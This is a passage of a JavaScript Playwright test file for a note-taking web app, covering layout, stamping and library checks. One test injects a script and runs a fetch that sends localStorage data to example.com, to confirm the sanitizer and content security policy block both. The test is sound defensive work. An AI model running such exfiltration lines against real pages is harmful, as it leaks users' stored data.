    for (const page of [phone, pc]) for (const view of ['Topics', 'Whole web']) { await page.click(`.views button:text("${view}")`); assert.deepEqual(await flaws(page), [], view); }
    await phone.click('.views button:text("Topics")'); for (const topic of topics) { await phone.click(`main > .web a[aria-label^="${topic},"]`); await phone.locator('.up').waitFor(); assert.deepEqual(await flaws(phone), [], topic); await phone.click('.up'); await phone.locator('.views').waitFor(); }

    await pc.locator('main > .web a[href="#note/n7"]').focus();
    const before = await places(pc); files['notes/loose.md'] = note('Joins', 'Joins', 'x'); files['notes/new.md'] = note('New idea', 'Basics', '[[Idea number 3]]');
    await comeBack(pc); await pc.locator('main > .web a[href="#note/new"]').waitFor(); const now = await places(pc);
    const moved = Object.entries(before).map(([href, [x, y]]) => Math.hypot(now[href][0] - x, now[href][1] - y)); assert.ok(Math.max(...moved) < 120 && moved.sort((a, b) => a - b)[22] < 30, `moved ${moved.map(Math.round)}`);
    assert.deepEqual(await flaws(pc), []);
    assert.equal(await pc.evaluate(() => document.activeElement.getAttribute('href')), '#note/n7');
    await pc.click('.views button:text("Topics")'); assert.deepEqual(await flaws(pc), []); // with a topic that has no links
    for (const slug of Object.keys(files)) delete files[slug];
    const four = ['Backpropagation', 'Interpretability', 'Standardisation', 'Personalisation']; four.forEach((topic, i) => { files[`notes/t${i}.md`] = note(`On ${topic}`, topic, i ? `[[On ${four[i - 1]}]]` : 'x'); });
    await phone.setViewportSize({ width: 320, height: 640 }); await phone.waitForTimeout(300); await comeBack(phone); await phone.locator('main > .web a[aria-label^="Backpropagation"]').waitFor(); assert.equal(await phone.locator('main > .web a').count(), 4); assert.deepEqual(await flaws(phone), []); // long names on a small screen
    const crowded = await pc.evaluate(async () => { // drawn without the page: webs with little room, and one with so many notes that some lines find no way
      const { drawWeb, roomFor } = await import('./web.js'), names = ['Trees', 'Preparing data', 'Measuring results', 'Regression', 'Window functions', 'Classification', 'Text', 'Reading files', 'Unsupervised', 'Maths'], bad = [];
      const draw = (items, lines, width, height) => drawWeb(items, lines, { width, height: Math.ceil(Math.max(height, roomFor(items, width))), label: 'x', linkTo: () => '#' });
      for (const width of [189, 237, 249, 324]) for (let n = 2; n < 14; n++) for (let t = 0; t < 5; t++) {
        const items = Array.from({ length: n }, (_, i) => ({ key: i, title: names[(i + t) % 10], r: 22, notes: [{ mark: '' }] }));
        const rooms = [...draw(items, items.slice(1).map((item, i) => [items[i], item]), width, n * 15400 / width).querySelectorAll('a')].map(a => { const [x, y] = a.getAttribute('transform').match(/[\d.]+/g).map(Number), at = k => +a.querySelector('.press').getAttribute(k); return [x + at('x'), y + at('y'), x + at('x') + at('width'), y + at('y') + at('height')]; });
        if (rooms.some((a, i) => rooms.slice(i + 1).some(b => a[0] < b[2] - 2 && b[0] < a[2] - 2 && a[1] < b[3] - 2 && b[1] < a[3] - 2))) bad.push(`${n} topics, ${width} wide`);
      }
      const items = Array.from({ length: 150 }, (_, i) => ({ slug: i, title: `Idea ${i}`, mark: '' })), web = document.body.appendChild(draw(items, items.flatMap((item, i) => (i ? [[item, items[i >> 1]], [item, items[(i * 5 + 7) % i]]] : [])).filter(([a, b]) => a !== b), 324, 8000));
      const dots = [...web.querySelectorAll('a')].map(a => a.getAttribute('transform').match(/[\d.]+/g).map(Number)), behind = line => { const far = line.getTotalLength(), ends = [line.getPointAtLength(0), line.getPointAtLength(far)], others = dots.filter(([x, y]) => !ends.some(end => Math.hypot(end.x - x, end.y - y) < 1)); for (let at = 0; at < far; at += 4) { const p = line.getPointAtLength(at); if (others.some(([x, y]) => Math.hypot(p.x - x, p.y - y) < 7)) return true; } return false; };
      const clear = [...web.querySelectorAll('.line:not(.faint)')].filter(behind).length, faint = web.querySelectorAll('.faint').length; web.remove(); return { bad, clear, faint: faint > 0 }; });
    assert.deepEqual(crowded, { bad: [], clear: 0, faint: true });
    const apart = await pc.evaluate(async () => { // one rusty and one forgotten note among forty: the signs, 14 wide, must not cover each other
      const { drawWeb } = await import('./web.js'), topic = { key: 'k', title: 'Big', r: 22, notes: Array.from({ length: 40 }, (_, i) => ({ mark: ['rusty', 'forgot'][i] ?? 'know it' })) };
      const at = [...drawWeb([topic], [], { width: 300, height: 200, label: 'x', linkTo: () => '#' }).querySelectorAll('g[transform]')].map(g => g.getAttribute('transform').match(/-?[\d.]+/g).map(Number)); return Math.min(...at.flatMap((a, i) => at.slice(i + 1).map(b => Math.hypot(a[0] - b[0], a[1] - b[1])))); });
    assert.ok(apart > 14, `${apart} apart`);
  });

  test('every file is asked for by its version, so an update never mixes old and new files', () => {
    for (const [file, text] of Object.entries(stamped())) assert.equal(readFileSync(new URL(`../${file}`, import.meta.url), 'utf8'), text, `${file}: run "npm run stamp"`);
  });

  test('the new app still works with the page from before an update', async t => {
    const { github, device } = await start(t), page = await device();
    await page.route(github.url, async route => { const now = await route.fetch(); await route.fulfill({ response: now, body: (await now.text()).replace(/<a id="map-link".*?<\/a>/, '') }); });
    await signIn(page, github.url); await open(page, 'Overfitting');
    assert.equal(await page.locator('#map-link').count(), 0);
  });

  test('a script hidden in a note does not run, and nothing can be sent elsewhere', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await open(page, 'Evil');
    await page.locator('article', { hasText: 'After' }).waitFor();
    await page.locator('article a', { hasText: 'click me' }).click({ force: true }).catch(() => {});
    assert.equal(await page.locator('article script, article iframe, article form, article [onerror], article [onload]').count(), 0);
    // second wall: put the same code in the page behind the sanitizer's back
    const result = await page.evaluate(async evil => {
      const box = document.createElement('div'); box.innerHTML = evil; document.body.append(box);
      const script = document.createElement('script'); script.textContent = "window.hacked = 'inline'"; document.body.append(script);
      box.querySelector('a').click();
      const sent = await fetch('https://example.com/?key=' + localStorage.library, { mode: 'no-cors' }).then(() => 'sent', () => 'refused');
      await new Promise(r => setTimeout(r, 300));
      return { hacked: window.hacked ?? 'no', sent };
    }, EVIL);
    assert.deepEqual(result, { hacked: 'no', sent: 'refused' });
  });

  test('the library files in vendor/ are the published ones', () => {
    for (const [ours, theirs] of [['marked.umd.js', 'marked/lib/marked.umd.js'], ['purify.min.js', 'dompurify/dist/purify.min.js'], ['katex.min.js', 'katex/dist/katex.min.js']]) {
      assert.ok(readFileSync(new URL(`../vendor/${ours}`, import.meta.url)).equals(readFileSync(new URL(`../node_modules/${theirs}`, import.meta.url))), ours);
    }
  });
});
